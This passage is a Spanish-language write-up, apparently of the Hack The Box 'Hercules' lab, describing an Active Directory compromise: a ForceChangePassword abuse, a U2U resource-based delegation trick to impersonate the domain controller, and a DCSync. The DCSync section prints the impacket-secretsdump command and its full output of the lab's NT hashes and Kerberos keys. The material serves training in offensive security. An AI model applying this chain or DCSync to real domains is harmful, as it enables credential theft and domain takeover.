La obtención de un contexto de autenticación válido correspondiente a IIS_Administrator permitió retomar el análisis de las relaciones de delegación Kerberos identificadas durante las fases anteriores de reconocimiento. En particular, la información recopilada mediante BloodHound había revelado una relación AllowedToAct entre la cuenta de equipo IIS_Webserver$ y el controlador de dominio, circunstancia compatible con la existencia de una configuración de delegación restringida basada en recursos (Resource-Based Constrained Delegation, RBCD).

Esta relación adquiría especial relevancia debido a que la delegación basada en recursos permite al sistema destinatario determinar qué principales de seguridad están autorizados para solicitar determinados tickets de servicio en representación de otras identidades. En consecuencia, el control sobre una cuenta de equipo comprendida en dicha relación podía introducir una vía de suplantación frente a servicios del controlador de dominio, siempre que se satisficieran los requisitos de autenticación y autorización establecidos por Kerberos.

La evaluación inicial permitió identificar una limitación significativa en la configuración de IIS_Webserver$: la ausencia de nombres principales de servicio (Service Principal Names, SPN) asociados a la cuenta. Esta circunstancia condicionaba la utilización de determinados procedimientos convencionales de delegación Kerberos, fundamentados en la interacción entre las extensiones Service for User to Self (S4U2Self) y Service for User to Proxy (S4U2Proxy).

<img src="assets/82.png">

Paralelamente, se examinó la posibilidad de utilizar una identidad de equipo alternativa para evaluar la relación de delegación. Sin embargo, la configuración del dominio presentaba restricciones adicionales, entre ellas un valor nulo para la cuota de creación de cuentas de equipo, representada mediante ms-DS-MachineAccountQuota. Asimismo, las autorizaciones disponibles no permitían modificar directamente el descriptor de seguridad del controlador de dominio ni alterar libremente la configuración de delegación existente.

La concurrencia de estas restricciones motivó un análisis más profundo de las propiedades criptográficas y de los mecanismos de emisión de tickets implementados por Kerberos. En particular, se examinó el comportamiento de las operaciones de autenticación User-to-User (U2U) y su posible interacción con las solicitudes de delegación de servicios, considerando las características de las claves criptográficas y de los tickets asociados a la identidad IIS_Webserver$. Las comprobaciones efectuadas sobre dicha cuenta permitieron modificar su material de autenticación y obtener posteriormente un Ticket Granting Ticket (TGT) mediante mecanismos compatibles con las claves disponibles.

La viabilidad de esta aproximación se sustentaba en una relación de autorización previamente identificada entre la identidad IIS_Administrator y la cuenta de equipo IIS_Webserver$. En particular, el análisis de los permisos efectivos del directorio permitió constatar que la primera disponía del derecho extendido ForceChangePassword sobre la segunda, autorización que facultaba para restablecer su contraseña sin necesidad de conocer el secreto de autenticación preexistente. Esta delegación constituía una capacidad de especial trascendencia, puesto que permitía intervenir directamente sobre el material de autenticación de una identidad de equipo vinculada a los servicios de la infraestructura.

Con objeto de verificar el alcance efectivo de dicha autorización, se utilizó bloodyAD desde un contexto de autenticación Kerberos correspondiente a IIS_Administrator, empleando el modificador -k para aprovechar las credenciales Kerberos disponibles. La operación se dirigió al restablecimiento de la contraseña de IIS_Webserver$, sin requerir el conocimiento de su valor original. La respuesta satisfactoria del controlador de dominio confirmó que la modificación había sido aceptada y que los permisos delegados resultaban suficientes para efectuar dicha operación administrativa sobre el objeto.

<img src="assets/83.png">

El restablecimiento satisfactorio de la contraseña permitió adquirir control sobre el secreto de autenticación de IIS_Webserver$, proporcionando la capacidad de acreditar la identidad de dicha cuenta ante los servicios del dominio que admitieran sus mecanismos de autenticación.

Una vez establecido el nuevo secreto de autenticación, se procedió a obtener su correspondiente hash NT, con el propósito de evaluar la utilización de mecanismos de autenticación compatibles con material criptográfico derivado de contraseñas. Para ello, se calculó localmente el valor asociado a la contraseña previamente establecida, obteniendo una representación criptográfica susceptible de ser utilizada por determinadas implementaciones de clientes Kerberos.

<img src="assets/84.png">

La disponibilidad de dicho valor permitió efectuar una comprobación de autenticación sin proporcionar nuevamente la contraseña en texto claro. Mediante las utilidades correspondientes de Impacket, se inició una solicitud de Ticket Granting Ticket (TGT) ante el centro de distribución de claves Kerberos del dominio hercules.htb, utilizando la identidad IIS_Webserver$ y el material criptográfico previamente calculado. En esta operación se empleó el hash NT como credencial, sin aportar un valor LM independiente, aprovechando la compatibilidad del procedimiento de autenticación con la clave suministrada.

La solicitud fue procesada satisfactoriamente por el controlador de dominio y permitió obtener un TGT válido para IIS_Webserver$, que quedó almacenado localmente para su utilización en las comprobaciones posteriores. Este resultado corroboró tanto la validez del secreto establecido durante el restablecimiento de contraseña como la posibilidad de autenticar la identidad de equipo mediante Kerberos utilizando el material criptográfico derivado.

<img src="assets/85.png">

El análisis del ticket recuperado, realizado mediante impacket-describeTicket, proporcionó información sobre sus componentes criptográficos y permitió examinar las características del material de sesión utilizado durante el intercambio Kerberos. 

<img src="assets/86.png">

La evaluación posterior puso de manifiesto una interacción relevante entre el contexto criptográfico y las operaciones de autenticación U2U. En las condiciones particulares de la infraestructura, esta circunstancia permitió superar las limitaciones que inicialmente impedían utilizar la relación de delegación identificada mediante BloodHound.

<img src="assets/87.png">

El aprovechamiento de dicha interacción permitió obtener un ticket de servicio asociado a la identidad de equipo del controlador de dominio, DC$, evidenciando que las restricciones inicialmente observadas sobre la configuración de los SPN no habían impedido materializar una operación de suplantación mediante los mecanismos de delegación disponibles. 

<img src="assets/88.png">

En el escenario analizado, las comprobaciones posteriores permitieron utilizar el contexto de autenticación obtenido para acceder a funcionalidades de replicación del directorio. Esta capacidad posibilitó efectuar una operación de extracción de información sensible mediante una técnica conocida como DCSync, fundamentada en la utilización de los mecanismos de replicación de Active Directory para recuperar material de autenticación almacenado en el dominio.

La operación permitió obtener el hash NT correspondiente a la cuenta Administrator, constituyendo una evidencia de compromiso de credenciales pertenecientes a una identidad administrativa de especial criticidad. Este resultado confirmó que la cadena de delegaciones y operaciones de autenticación previamente analizada había alcanzado capacidades con repercusiones directas sobre la confidencialidad de los secretos del dominio.

```text
┌──(usuario㉿kali)-[~/HTB/Hercules/content]
└─$ KRB5CCNAME='DC$@host_dc.hercules.htb@HERCULES.HTB.ccache' impacket-secretsdump -k dc.hercules.htb
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies 

[-] Policy SPN target name validation might be restricting full DRSUAPI dump. Try -just-dc-user
[*] Dumping Domain Credentials (domain\uid:rid:lmhash:nthash)
[*] Using the DRSUAPI method to get NTDS.DIT secrets
Administrator:500:aad3b435b51404eeaad3b435b51404ee:56855ee6b7570edefde6ac262200756e:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
krbtgt:502:aad3b435b51404eeaad3b435b51404ee:aa9d05e554420b27186ffe97882303c2:::
hercules.htb\taylor.m:1120:aad3b435b51404eeaad3b435b51404ee:952294bde2537ad3568133085a74d4b2:::
hercules.htb\fernando.r:1121:aad3b435b51404eeaad3b435b51404ee:e5ffd06fa27b1580198631558b564a61:::
hercules.htb\james.s:1122:aad3b435b51404eeaad3b435b51404ee:c23578256755003649011ee7c9fef7b2:::
hercules.htb\anthony.r:1123:aad3b435b51404eeaad3b435b51404ee:c23578256755003649011ee7c9fef7b2:::
hercules.htb\iis_webserver$:1124:aad3b435b51404eeaad3b435b51404ee:38c877058c2df94aa8abcc56a31c6eb4:::
hercules.htb\iis_hadesapppool$:1125:aad3b435b51404eeaad3b435b51404ee:d5c8594cd155ad4d55ed928f8d158d33:::
hercules.htb\iis_apppoolidentity$:1126:aad3b435b51404eeaad3b435b51404ee:d5c8594cd155ad4d55ed928f8d158d33:::
hercules.htb\iis_defaultapppool$:1127:aad3b435b51404eeaad3b435b51404ee:d5c8594cd155ad4d55ed928f8d158d33:::
hercules.htb\auditor:1128:aad3b435b51404eeaad3b435b51404ee:a9285c625af80519ad784729655ff325:::
hercules.htb\vincent.g:1129:aad3b435b51404eeaad3b435b51404ee:1d1b98effbbab0dd5ff56d95912d8a50:::
hercules.htb\nate.h:1130:aad3b435b51404eeaad3b435b51404ee:1d1b98effbbab0dd5ff56d95912d8a50:::
hercules.htb\stephen.m:1131:aad3b435b51404eeaad3b435b51404ee:9aaaedcb19e612216a2dac9badb3c210:::
hercules.htb\mark.s:1132:aad3b435b51404eeaad3b435b51404ee:9aaaedcb19e612216a2dac9badb3c210:::
hercules.htb\elijah.m:1133:aad3b435b51404eeaad3b435b51404ee:1d1b98effbbab0dd5ff56d95912d8a50:::
hercules.htb\angelo.o:1134:aad3b435b51404eeaad3b435b51404ee:1d1b98effbbab0dd5ff56d95912d8a50:::
hercules.htb\ashley.b:1135:aad3b435b51404eeaad3b435b51404ee:1e719fbfddd226da74f644eac9df7fd2:::
hercules.htb\clarissa.c:1136:aad3b435b51404eeaad3b435b51404ee:924ebb8d5e7f953241252cf64e84ee58:::
hercules.htb\winda.s:1137:aad3b435b51404eeaad3b435b51404ee:924ebb8d5e7f953241252cf64e84ee58:::
hercules.htb\rene.s:1138:aad3b435b51404eeaad3b435b51404ee:924ebb8d5e7f953241252cf64e84ee58:::
hercules.htb\will.s:1139:aad3b435b51404eeaad3b435b51404ee:d620c64ffab6d700658d26648c6c7b65:::
hercules.htb\zeke.s:1140:aad3b435b51404eeaad3b435b51404ee:d620c64ffab6d700658d26648c6c7b65:::
hercules.htb\adriana.i:1141:aad3b435b51404eeaad3b435b51404ee:d620c64ffab6d700658d26648c6c7b65:::
hercules.htb\tish.c:1142:aad3b435b51404eeaad3b435b51404ee:d620c64ffab6d700658d26648c6c7b65:::
hercules.htb\jennifer.a:1143:aad3b435b51404eeaad3b435b51404ee:d620c64ffab6d700658d26648c6c7b65:::
hercules.htb\shae.j:1144:aad3b435b51404eeaad3b435b51404ee:d620c64ffab6d700658d26648c6c7b65:::
hercules.htb\joel.c:1145:aad3b435b51404eeaad3b435b51404ee:d620c64ffab6d700658d26648c6c7b65:::
hercules.htb\jacob.b:1146:aad3b435b51404eeaad3b435b51404ee:d620c64ffab6d700658d26648c6c7b65:::
hercules.htb\web_admin:1147:aad3b435b51404eeaad3b435b51404ee:bba073b6255e15b30ac6204d67933ad8:::
hercules.htb\bob.w:1148:aad3b435b51404eeaad3b435b51404ee:8a65c74e8f0073babbfac6725c66cc3f:::
hercules.htb\ken.w:1149:aad3b435b51404eeaad3b435b51404ee:bbe608565f201166999904e40c967c7b:::
hercules.htb\johnathan.j:1150:aad3b435b51404eeaad3b435b51404ee:5809e5fc2ca162d909b15c62d7c3707c:::
hercules.htb\harris.d:1151:aad3b435b51404eeaad3b435b51404ee:bba073b6255e15b30ac6204d67933ad8:::
hercules.htb\ray.n:1152:aad3b435b51404eeaad3b435b51404ee:bba073b6255e15b30ac6204d67933ad8:::
hercules.htb\natalie.a:1153:aad3b435b51404eeaad3b435b51404ee:a023eb224e137b1c28de1a50d12519d5:::
hercules.htb\ramona.l:1154:aad3b435b51404eeaad3b435b51404ee:bba073b6255e15b30ac6204d67933ad8:::
hercules.htb\fiona.c:1155:aad3b435b51404eeaad3b435b51404ee:bba073b6255e15b30ac6204d67933ad8:::
hercules.htb\patrick.s:1156:aad3b435b51404eeaad3b435b51404ee:08cbc306325b2ef9da7bbdb85e528613:::
hercules.htb\tanya.r:1157:aad3b435b51404eeaad3b435b51404ee:08cbc306325b2ef9da7bbdb85e528613:::
Admin:5103:aad3b435b51404eeaad3b435b51404ee:ef0e8c35557ed7790eb8499fc1c24fb6:::
DC$:1000:aad3b435b51404eeaad3b435b51404ee:7c7bce40e7a8a844c3804f26da28a858:::
[*] Kerberos keys grabbed
Administrator:aes256-cts-hmac-sha1-96:7ee4577fd299aa0fa5b8a0643426ff61501f42201f769afce56d633f29044168
Administrator:aes128-cts-hmac-sha1-96:6d25866356feeea0abf920fd58fccf03
Administrator:des-cbc-md5:e5d92fc1b3704a15
krbtgt:aes256-cts-hmac-sha1-96:e913bbe5bca77dda3c1ae1c2d612e031acc27c6c20dfb02b14844da62d074ee2
krbtgt:aes128-cts-hmac-sha1-96:b88e36f733e6b0d30ce43235ba89842b
krbtgt:des-cbc-md5:ad73d9709ee0164f
hercules.htb\taylor.m:aes256-cts-hmac-sha1-96:07b98ea839deca57827cf6f3db757d368150878a55746ffc3804e9a672e17e23
hercules.htb\taylor.m:aes128-cts-hmac-sha1-96:31abfeca89272d6ef2d916a371fc7c95
hercules.htb\taylor.m:des-cbc-md5:2068610d3898f14a
hercules.htb\fernando.r:aes256-cts-hmac-sha1-96:d51bfa7ca7ea238c5c833d4e16493694a765ffdf49ea28b7ae210a4248e9e1c5
hercules.htb\fernando.r:aes128-cts-hmac-sha1-96:46d8c64932678ef16f9f6725bc71a648
hercules.htb\fernando.r:des-cbc-md5:dc4961ef40b9f8ad
hercules.htb\james.s:aes256-cts-hmac-sha1-96:cd5f05ea75cb4a942fecf5f4562fd6bcb3a7dd19fc15a5f0a147bf3ff84b3753
hercules.htb\james.s:aes128-cts-hmac-sha1-96:ca009a69ebcff1792b1f3a2cb7dc9a57
hercules.htb\james.s:des-cbc-md5:760d913be07c97ba
hercules.htb\anthony.r:aes256-cts-hmac-sha1-96:93d66010169946e498aef06eaf0b9ba2611f45b8e38aa0208fc0b067bd1d4668
hercules.htb\anthony.r:aes128-cts-hmac-sha1-96:51403f6d7e2f363eab47e5945b367357
hercules.htb\anthony.r:des-cbc-md5:d93de3c13b100bc7
hercules.htb\iis_hadesapppool$:aes256-cts-hmac-sha1-96:2b0ddb8ee053dd81ab3f56ff1f3803e72fa5dad6106f2e3e5da910956c5ca05c
hercules.htb\iis_hadesapppool$:aes128-cts-hmac-sha1-96:042ceee5da6879a9a75e4d39a8336539
hercules.htb\iis_hadesapppool$:des-cbc-md5:f7d05202c4404fcb
hercules.htb\iis_apppoolidentity$:aes256-cts-hmac-sha1-96:48c4b10a55ddd53c38567b93d29854aac995af72fa3bc6c2a48a2fcd5694d8d0
hercules.htb\iis_apppoolidentity$:aes128-cts-hmac-sha1-96:58ea15d4f45d6e8c95613774f2a520ab
hercules.htb\iis_apppoolidentity$:des-cbc-md5:5d89bcc45d9d9738
hercules.htb\iis_defaultapppool$:aes256-cts-hmac-sha1-96:62ff786d017770f69241f04296a65858ffc17976e5f23c623a98ac7a214d86c0
hercules.htb\iis_defaultapppool$:aes128-cts-hmac-sha1-96:5664d1352a5ad8107f4221c802187958
hercules.htb\iis_defaultapppool$:des-cbc-md5:681092c1d9e99285
hercules.htb\auditor:aes256-cts-hmac-sha1-96:ae7fa93d07857c57a1f447a11639ca11c2c37975b8c7b7cc9a13c10dd1048b87
hercules.htb\auditor:aes128-cts-hmac-sha1-96:0676ae731f875f6ff8b3caeb8de61b2d
hercules.htb\auditor:des-cbc-md5:f13eec86b515b662
hercules.htb\vincent.g:aes256-cts-hmac-sha1-96:42e31cb44638ae124cfb02a810a8d49c6376616c93ea51e43ac2f7799a668132
hercules.htb\vincent.g:aes128-cts-hmac-sha1-96:979c95cba656605aeb3c1141ea13c013
hercules.htb\vincent.g:des-cbc-md5:c4262a762902c8cb
hercules.htb\nate.h:aes256-cts-hmac-sha1-96:ccd5e253768c410bb474a34f5a5182a514f3e5312518bec2652fe164f029f652
hercules.htb\nate.h:aes128-cts-hmac-sha1-96:55ace1e82eaf785b3c92429725ff6721
hercules.htb\nate.h:des-cbc-md5:a2f7739df264581a
hercules.htb\stephen.m:aes256-cts-hmac-sha1-96:1ab0ef54279ae5799ecfbd6fda5da053b38200bfe4770a80bdb3875fbaa945db
hercules.htb\stephen.m:aes128-cts-hmac-sha1-96:bbc81c6e239c77655128bdc1c344824c
hercules.htb\stephen.m:des-cbc-md5:d051757cb9e002ae
hercules.htb\mark.s:aes256-cts-hmac-sha1-96:774fec322580dc16e52c7d51e0674f0ed3914a22e4eb0113ab0fba71840b018a
hercules.htb\mark.s:aes128-cts-hmac-sha1-96:e8a5008fd4504f0720d572f59a877efb
hercules.htb\mark.s:des-cbc-md5:97c1549ea840d625
hercules.htb\elijah.m:aes256-cts-hmac-sha1-96:e98550eac32381d51c41517eefec1cd4446e3e9bd951e08ae3c066a096f3fc7d
hercules.htb\elijah.m:aes128-cts-hmac-sha1-96:3b6be8c40a29ef71fd368b91305331a7
hercules.htb\elijah.m:des-cbc-md5:98206254381a76ce
hercules.htb\angelo.o:aes256-cts-hmac-sha1-96:3f48419ceb427233e0f785dadbc8061ea5321914aae7c48d9d37a9ccf24ddb9b
hercules.htb\angelo.o:aes128-cts-hmac-sha1-96:977b7d37961eab09a8cf99b54f6870bc
hercules.htb\angelo.o:des-cbc-md5:19ea9dceb562d64f
hercules.htb\ashley.b:aes256-cts-hmac-sha1-96:4642fc3846aa1beb5ab300ac26de6a30955461b85768b5226ed677e96fbc15f7
hercules.htb\ashley.b:aes128-cts-hmac-sha1-96:2db1f8377e4fbf4334179397fc97779a
hercules.htb\ashley.b:des-cbc-md5:3d8fb086f24064f2
hercules.htb\clarissa.c:aes256-cts-hmac-sha1-96:55e2737cb7ee0780cfbd9bcbfd1a931797774e8ed5c9586366ddf66fa6c59b30
hercules.htb\clarissa.c:aes128-cts-hmac-sha1-96:16574d42be04708b10478a0160c7d5bf
hercules.htb\clarissa.c:des-cbc-md5:897cc42f3425793d
hercules.htb\winda.s:aes256-cts-hmac-sha1-96:b0a7c3665d08afdb3c9e69d2da1ea86aa302e6bfa9c9c4a997d4949818a60239
hercules.htb\winda.s:aes128-cts-hmac-sha1-96:95e93701d05ee7b165c6999515710f85
hercules.htb\winda.s:des-cbc-md5:dacbd3fea76440ea
hercules.htb\rene.s:aes256-cts-hmac-sha1-96:a5e77806c53a03e6cdc3e039c57651bc91fdb50a90456bbd6df3dbce4326b7e9
hercules.htb\rene.s:aes128-cts-hmac-sha1-96:4aef767f89075713fbe8003649da0326
hercules.htb\rene.s:des-cbc-md5:54e9835407767a46
hercules.htb\will.s:aes256-cts-hmac-sha1-96:a3431716086f8b75686d235cab875b28d71a406834da2e13278abedb0138b0a6
hercules.htb\will.s:aes128-cts-hmac-sha1-96:60fc61cab84a22fb214819ce20c12e1c
hercules.htb\will.s:des-cbc-md5:25ae8f7673e0a70e
hercules.htb\zeke.s:aes256-cts-hmac-sha1-96:e2382e136cfc10abaf6827c30145a72a77b54a19ea835251e9f81f6fd687fc71
hercules.htb\zeke.s:aes128-cts-hmac-sha1-96:c304abccef27cb190fb6cc99308408f5
hercules.htb\zeke.s:des-cbc-md5:d36e31299102583d
hercules.htb\adriana.i:aes256-cts-hmac-sha1-96:f66e40133789f42dc3c1d54077784c965a45fdd530261ba478eb18f3aba68952
hercules.htb\adriana.i:aes128-cts-hmac-sha1-96:77660edd07df04b5e3b827308d628f1b
hercules.htb\adriana.i:des-cbc-md5:c1732380e394f45b
hercules.htb\tish.c:aes256-cts-hmac-sha1-96:d40b3d0a9a87be374c9e042155cc47cdadbe5d1fab673ee46b81a170cd756586
hercules.htb\tish.c:aes128-cts-hmac-sha1-96:d398f20152253f26fdc9153c54d184a3
hercules.htb\tish.c:des-cbc-md5:ba86fef4fb07c279
hercules.htb\jennifer.a:aes256-cts-hmac-sha1-96:89f43c3e2e6f276159fdb2e2196bf37aa57c6a701a998829ce77b847e0c0347b
hercules.htb\jennifer.a:aes128-cts-hmac-sha1-96:e9d8de0b0543f65514f5caf5070d3385
hercules.htb\jennifer.a:des-cbc-md5:2f686779d01cb90e
hercules.htb\shae.j:aes256-cts-hmac-sha1-96:d9bbef8adf738b68ff3ddf404d4883d381aa19f050d740178b98585cdd702609
hercules.htb\shae.j:aes128-cts-hmac-sha1-96:960127296ec121040cfabdab2655bd52
hercules.htb\shae.j:des-cbc-md5:ade3e66ef2206880
hercules.htb\joel.c:aes256-cts-hmac-sha1-96:4e8151abee9601cbe483074e7b4f81c42e84212c6643deb1e7185121f56096d1
hercules.htb\joel.c:aes128-cts-hmac-sha1-96:cf2cf63f803c325c16b7a5231590a7ad
hercules.htb\joel.c:des-cbc-md5:e9c8fd49d90ba10b
hercules.htb\jacob.b:aes256-cts-hmac-sha1-96:f8eefb4959850a0deaf143a61287c424da7ebd8ee7ce3b634379b92fe237fa4e
hercules.htb\jacob.b:aes128-cts-hmac-sha1-96:1151ec1eca77cada4eb4ea598ee27148
hercules.htb\jacob.b:des-cbc-md5:3b0857d5c8d50134
hercules.htb\web_admin:aes256-cts-hmac-sha1-96:c6058e481e35910accaf63a279e3932cc8bc4c1f79cee8ffad03c286234336ef
hercules.htb\web_admin:aes128-cts-hmac-sha1-96:ce9db3f7fe9967c384f4bb0f7b97960a
hercules.htb\web_admin:des-cbc-md5:7f6e4cd91c08c8df
hercules.htb\bob.w:aes256-cts-hmac-sha1-96:59a5880cf9d8be2b955ae135494077d61fab893638eea633eab4b5c81e784571
hercules.htb\bob.w:aes128-cts-hmac-sha1-96:1a687d999e4198a965918758c3f8cce1
hercules.htb\bob.w:des-cbc-md5:f1df7a911c75945b
hercules.htb\ken.w:aes256-cts-hmac-sha1-96:17249fa7febeb8a84fc70d418e7c0c898ebef5583756cd498d547df3d9495211
hercules.htb\ken.w:aes128-cts-hmac-sha1-96:72bc6bb48c7c5312703924899fc60cc3
hercules.htb\ken.w:des-cbc-md5:f2384f6d4c5b75b0
hercules.htb\johnathan.j:aes256-cts-hmac-sha1-96:c52bca3f1343c33bb37200a87a26e8046c03ac768744bc6568d9c653d7b0f5ea
hercules.htb\johnathan.j:aes128-cts-hmac-sha1-96:5710dab9467947e446f654672ff98d84
hercules.htb\johnathan.j:des-cbc-md5:9e495776a75b5eba
hercules.htb\harris.d:aes256-cts-hmac-sha1-96:242b4b2960d5e45e02ae9575a06815c1038eecb748c070ba719a6f9dcd799e96
hercules.htb\harris.d:aes128-cts-hmac-sha1-96:12a6b6553154dfdad035d65479b804dc
hercules.htb\harris.d:des-cbc-md5:25a204d325019437
hercules.htb\ray.n:aes256-cts-hmac-sha1-96:865b66f58f0b3a528ba3b4fdf3f41c7a32df25bfde5b58f197fada5d854bba4f
hercules.htb\ray.n:aes128-cts-hmac-sha1-96:a522ccba1e2e6eba9340fbd857e70f9a
hercules.htb\ray.n:des-cbc-md5:620bcd01d9d0eae5
hercules.htb\natalie.a:aes256-cts-hmac-sha1-96:96c1eecee203a3f461d73450cc2f8973c66e947ca2327adba6697188bedf6f1d
hercules.htb\natalie.a:aes128-cts-hmac-sha1-96:691f532656d93730b32c68e5410fe549
hercules.htb\natalie.a:des-cbc-md5:1591b576f8a74646
hercules.htb\ramona.l:aes256-cts-hmac-sha1-96:40c14521627c473a0cefa7c81491443d98fd685b6758a79cab5e2b48d4fd349f
hercules.htb\ramona.l:aes128-cts-hmac-sha1-96:dc0490ede5dfbee7ea7bca4eb7178a95
hercules.htb\ramona.l:des-cbc-md5:b9e302ab49a21ac2
hercules.htb\fiona.c:aes256-cts-hmac-sha1-96:cd914a62c5742dcd5cd1440228188045f8e173395210b23e2c8393d5f05fd1ad
hercules.htb\fiona.c:aes128-cts-hmac-sha1-96:38811dcdc8cd2cb426321c1500b21085
hercules.htb\fiona.c:des-cbc-md5:d64a6e6475267008
hercules.htb\patrick.s:aes256-cts-hmac-sha1-96:2c2068e619487a205eab14e4d5bf5052c8376a36c78cd866b2cfdd9bf42d0ceb
hercules.htb\patrick.s:aes128-cts-hmac-sha1-96:609b2cd845b751ebee40d729693f2fea
hercules.htb\patrick.s:des-cbc-md5:2ac4291ae36bdc38
hercules.htb\tanya.r:aes256-cts-hmac-sha1-96:f93584d24b6563ae5f706d97017beef9d1da0ed006cf8222f7d4cdee1a0228da
hercules.htb\tanya.r:aes128-cts-hmac-sha1-96:37c87d3c4074eecb525e563e088099c5
hercules.htb\tanya.r:des-cbc-md5:196238cd6da489b6
Admin:aes256-cts-hmac-sha1-96:e420c6133c98dcdfa42a8b9ad80fa780d5dc55f0566d1ba46d99348095c28fd2
Admin:aes128-cts-hmac-sha1-96:44f4f0d4c7afe4fdc0368bdc0e81b7f9
Admin:des-cbc-md5:6298e35e4c94e580
DC$:aes256-cts-hmac-sha1-96:6e94735435a7ff5f51b5cb7835505f0324ddd0d18a3e5f613735d25fc7eb517e
DC$:aes128-cts-hmac-sha1-96:6b4da62f1962fb9707c17ff3fb99df5a
DC$:des-cbc-md5:ab1c61739d1f2a37
[*] Cleaning up... 
```

La disponibilidad del material criptográfico asociado a Administrator permitió realizar una comprobación adicional de autenticación Kerberos mediante un mecanismo compatible con la utilización de claves derivadas de credenciales NTLM. La operación concluyó satisfactoriamente y proporcionó un ticket Kerberos válido para dicha identidad, acreditando que el material recuperado podía emplearse para establecer un contexto de autenticación privilegiado. 

<img src="assets/89.png">

Finalmente, se procedió a verificar el alcance efectivo del compromiso mediante el establecimiento de una sesión remota a través de Windows Remote Management (WinRM). La autenticación utilizando el contexto de seguridad de Administrator resultó satisfactoria, permitiendo acceder al controlador de dominio bajo dicha identidad.

La obtención de acceso remoto autenticado como Administrator, precedida por la recuperación de material de autenticación mediante los servicios de replicación del directorio, constituyó la evidencia definitiva del compromiso del sistema evaluado. La secuencia permitió demostrar que las relaciones de delegación existentes, combinadas con el control progresivo de identidades y la utilización de mecanismos de autenticación Kerberos, podían conducir a la adquisición de capacidades administrativas sobre un componente crítico de la infraestructura.

<img src="assets/90.png">
